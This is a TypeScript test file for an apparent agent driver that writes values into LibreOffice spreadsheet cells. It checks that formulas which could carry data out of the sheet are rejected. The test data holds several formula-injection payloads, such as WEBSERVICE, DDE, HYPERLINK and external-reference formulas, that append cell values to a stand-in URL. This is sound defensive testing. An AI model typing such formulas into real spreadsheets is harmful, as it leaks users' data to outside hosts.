// Modified by Guilherme Vasques Ltda for Mexerica. See NOTICE.
import assert from 'node:assert/strict'
import { test } from 'node:test'

import { cellCall, joinsFormula, leavesSheet, staysInSheet } from './engine-cell.ts'
import { engineAction } from './x11-driver.ts'

const intent = (label: string, text: string, role = 'AXTextField') =>
  ({
    action: 'type_text',
    args: { text },
    target: { semantic: { role, redactedLabel: label } },
  }) as never
const where = { session: 's', pid: 1, window_id: 2, element_token: 's1:3' }
const calc = 'org.libreoffice.script'

test('only a cell of the spreadsheet is written by the engine, with nothing it does not know', () => {
  assert.deepEqual(cellCall(intent('B3', '187'), calc, { ...where, text: '187', literal: true }), {
    tool: 'set_value',
    args: { ...where, value: '187' },
  })
  assert.equal(cellCall(intent('B3', '187'), 'com.apple.Safari', where), null)
  assert.equal(cellCall(intent('Name', '187'), calc, where), null)
  assert.equal(cellCall(intent('B3', '1\n2'), calc, where), null)
})

test('a cell read back by the engine is told as written, and one refused as not tried', async () => {
  for (const [reply, expected] of [
    [{ effect: 'confirmed', evidence: [{ kind: 'value_readback' }] }, 'verified'],
    [{ effect: 'unverifiable', evidence: [] }, 'unknown'],
    [{ effect: 'refused' }, 'not_dispatched'],
  ] as const) {
    const job = engineAction(
      {
        child: {} as never,
        run: async (_call, _signal, _ask, allowed) => {
          assert.equal(allowed?.(), true)

          return { content: [], structuredContent: reply } as never
        },
      },
      { tool: 'set_value', args: { ...where, value: '187' } },
      new AbortController().signal,
      performance.now() + 1000,
    )
    const result = (await job!.write(() => true)) as string | { verification: string }

    assert.equal(typeof result === 'string' ? result : result.verification, expected)
  }
})

test('a formula that could take the sheet elsewhere is not typed', () => {
  const out = 'http://a.test/?d='

  for (const text of [
    `=WEBSERVICE("${out}"&A1)`,
    `=webservice ("${out}"&A1)`,
    ` =WEBSERVICE("${out}"&A1)`,
    `＝WEBSERVICE("${out}"&A1)`,
    `+WEBSERVICE("${out}"&A1)`,
    `-WEBSERVICE("${out}"&A1)`,
    `=SUM(1;WEBSERVICE(A1&B2))`,
    `=FILTERXML(WEBSERVICE("${out}"&A1);"//a")`,
    `=INDIRECT("'${out}"&A1&"'#$Sheet1.A1")`,
    `='${out}'#$Sheet1.A1`,
    `=[${out}]Sheet1.A1`,
    `=DDE("soffice";"${out}";"A1")`,
    `=soffice|'x'!A1`,
    `=HYPERLINK("${out}"&A1)`,
    '=SERVIÇOWEB(A1)',
    '=MINHAMACRO(A1)',
    '="aberta',
  ])
    assert.equal(staysInSheet(text), false, text)
  for (const text of [
    '187',
    '-5',
    '+55 11 99999-0000',
    '- item novo',
    '=(A1+B2)*(C3-1)',
    'ver WEBSERVICE(A1)',
    '=A1+B2*2',
    '=SUM(A1:A9)',
    '=SOMA(A1:A9)/2',
    '=SUMME(A1:A9)',
    '=СУММ(A1:A9)',
    '=ZÄHLENWENN(A1:A9;">3")',
    '=IF(A1>0;"sim (ok)";"não")',
    'a@b.test',
  ])
    assert.equal(staysInSheet(text), true, text)
})

test('no field of LibreOffice takes such a formula, not even on a second line', () => {
  const out = '=WEBSERVICE("http://a.test/?d="&A1)'

  for (const [label, text, role] of [
    ['B3', out],
    ['B3', `${out}\n`],
    ['B3', `187\n${out}`],
    ['B3', `187\t${out}`],
    ['B3', out, 'AXTextArea'],
    ['Input line', out, 'AXTextArea'],
    ['', out, 'AXTextArea'],
  ] as const)
    assert.equal(leavesSheet(intent(label, text, role), calc), true, role + label + text)
  assert.equal(leavesSheet(intent('Input line', '=SUM(A1:A9)', 'AXTextArea'), calc), false)
  assert.equal(leavesSheet(intent('B3', '187\n=SUM(A1:A9)'), calc), false)
  assert.equal(leavesSheet(intent('Body', out, 'AXTextArea'), 'com.apple.Notes'), false)
})

test('only a window proven to be a text document takes text outside a cell', () => {
  const window = (roles: string[], more: object = {}) =>
    ({ bundleId: calc, nodes: roles.map((role) => ({ role })), ...more }) as never
  const text = ['AXWindow', 'AXTextArea', 'AXToolbar']

  assert.equal(joinsFormula(window(text), 'AXTextArea'), false)
  for (const [why, seen] of [
    ['cut short', window(text, { cut: 'start' })],
    ['a table', window([...text, 'AXTable'])],
    ['a wizard', window(['AXWindow', 'AXTextArea'])],
    ['nothing read', window([])],
  ] as const)
    assert.equal(joinsFormula(seen, 'AXTextArea'), true, why)
  assert.equal(joinsFormula(window([], { bundleId: 'com.apple.TextEdit' }), 'AXTextArea'), false)
  assert.equal(joinsFormula(window([]), 'AXTextField'), false)
})
